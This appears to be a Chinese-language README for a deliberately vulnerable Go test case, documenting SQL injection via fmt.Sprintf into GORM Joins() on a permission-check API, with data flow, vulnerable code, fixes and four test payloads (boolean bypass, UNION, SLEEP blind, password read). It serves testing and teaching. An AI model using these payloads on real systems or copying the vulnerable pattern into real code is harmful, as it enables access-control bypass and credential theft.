# SQLInjection11 - GORM Joins() 注入（无防护）

## 漏洞概述

| 属性 | 值 |
|-----|---|
| 漏洞类型 | SQL 注入 |
| 防护状态 | 无防护 |
| 业务场景 | 权限管理 |
| Sink 方法 | GORM `Joins()` |
| 端口 | 8088 |

## 数据流

```
GET /api/permissions/check?resource_type=admin&user_id=1
    ↓
internal/handler/permission_controller.go  (SOURCE：直接提取 resource_type 参数，无验证)
    ↓ resourceType 直接透传
internal/service/permission_service.go     (PROPAGATION：无任何过滤)
    ↓ resourceType 直接透传
internal/repository/permission_repository.go
    ↓ joinClause = fmt.Sprintf("JOIN resources ON ... type = '%s'", resourceType)
    ↓ db.Joins(joinClause).Where(...).Find()  [SINK]
```

## 核心漏洞

Repository 层使用 `fmt.Sprintf` 将用户输入直接嵌入 JOIN 子句字符串，再传入 GORM `Joins()` 方法：

```go
// VULNERABLE - resourceType 直接来自用户输入
joinClause := fmt.Sprintf(
    "JOIN resources ON permissions.resource_id = resources.id AND resources.type = '%s'",
    resourceType,
)
pr.db.Joins(joinClause)
```

当 `resource_type = "admin' OR '1'='1"` 时生成：
```sql
SELECT * FROM permissions
JOIN resources ON permissions.resource_id = resources.id AND resources.type = 'admin' OR '1'='1'
WHERE permissions.user_id = ?
```

## 注入点

| 参数 | 位置 | 注入类型 |
|-----|------|---------|
| `resource_type` | `Joins()` 方法（经由 fmt.Sprintf） | 布尔注入、UNION 注入 |

## 测试 Payload

```bash
# 1. 布尔注入 - 绕过权限检查
GET /api/permissions/check?resource_type=admin' OR '1'='1&user_id=1

# 2. 闭合引号注入
GET /api/permissions/check?resource_type=admin' AND 1=2 UNION SELECT id,user_id,resource_id,action,granted_at FROM permissions--&user_id=1

# 3. 时间盲注
GET /api/permissions/check?resource_type=admin' AND SLEEP(5)--&user_id=1

# 4. 读取其他表数据
GET /api/permissions/check?resource_type=x' UNION SELECT 1,2,3,password,5 FROM users WHERE '1'='1&user_id=1
```

## 修复建议

使用参数化的 JOIN 条件：

```go
// 正确做法 1：精确白名单
allowedResourceTypes := map[string]bool{
    "admin": true, "user": true, "service": true,
}
if !allowedResourceTypes[resourceType] {
    return nil, errors.New("invalid resource type")
}

// 正确做法 2：使用 GORM 参数化 JOIN
db.Joins("JOIN resources ON permissions.resource_id = resources.id AND resources.type = ?", resourceType)
```
